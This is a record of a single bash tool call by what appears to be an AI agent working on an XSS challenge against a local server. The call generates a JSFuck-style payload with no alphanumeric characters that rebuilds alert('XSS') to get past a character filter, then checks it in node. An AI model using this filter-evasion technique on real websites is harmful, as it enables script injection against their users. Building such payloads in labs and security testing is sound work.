# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 python3 - \u003c\u003c'PY'\n\ndef num(n):\n    if n == 0:\n        return \"+[]\"\n    return \"(\" + \"+\".join([\"+!![]\"]*n) + \")\"\n\nSTRS = {\n 'false': \"(![]+[])\",\n 'true': \"(!![]+[])\",\n 'undef': \"([][[]]+[])\",\n 'nan': \"(+[![]]+[])\",\n 'obj': \"({}+[])\",\n}\nCH = {\n 'a':('false',1),'b':('obj',2),'c':('obj',5),'d':('undef',2),'e':('false',4),\n 'f':('false',0),'i':('undef',5),'j':('obj',3),'l':('false',2),'n':('undef',1),\n 'o':('obj',1),'r':('true',1),'s':('false',3),'t':('true',0),'u':('true',2),\n 'O':('obj',8),' ':('obj',7),'N':('nan',0),\n}\n\ndef ch(c):\n    if c.isdigit():\n        return \"((\" + num(int(c)) + \"+[])[+[]])\"\n    s,i = CH[c]\n    return \"(\" + STRS[s] + \")[\" + num(i) + \"]\"\n\ndef st(lit):\n    return \"(\" + \"+\".join(ch(c) for c in lit) + \")\"\n\nF = \"[]\" + \"[\" + st(\"filter\") + \"]\" + \"[\" + st(\"constructor\") + \"]\"\nesc_fn = F + \"(\" + st(\"return escape\") + \")()\"\nunesc_fn = F + \"(\" + st(\"return unescape\") + \")()\"\npercent = \"(\" + esc_fn + \"(\" + st(\" \") + \"))[+[]]\"\n\n# 'p' from (+location)  -\u003e \"http://localhost:5000/...\" index 3 = 'p'\np_char = \"((\" + F + \"(\" + st(\"return location\") + \")()+[])[\" + num(3) + \"])\"\n\ndef ch2(c):\n    if c == '%':\n        return \"(\" + percent + \")\"\n    if c == 'p':\n        return p_char\n    return ch(c)\n\ndef st2(lit):\n    return \"(\" + \"+\".join(ch2(c) for c in lit) + \")\"\n\ncode = 'alert(\"XSS\")'\nenc = ''.join('%%%02x' % ord(c) for c in code)\nexpr = F + \"(\" + unesc_fn + st2(enc) + \")()\"\nopen('/tmp/expr.txt','w').write(expr)\nprint('enc:', enc)\nprint('expr_len:', len(expr))\nbad = sorted(set([c for c in expr if c.isalnum() or c in '\u003c\u003e']))\nprint('bad_chars:', bad)\nPY\n\necho '--- node verify ---'\nnode -e '\nconst fs=require(\"fs\");\nconst expr=fs.readFileSync(\"/tmp/expr.txt\",\"utf8\");\nlet got=null;\nglobal.alert=(m)=\u003e{got=String(m);};\nglobal.location=\"http://localhost:5000/static/abc.html\";\ntry{ eval(expr); }catch(e){ console.log(\"EVAL_ERROR:\", e.message); }\nconsole.log(\"ALERT_VALUE:\", JSON.stringify(got));\n'","timeout":60},"identifier":"gen_and_verify_jsfuck"}
```

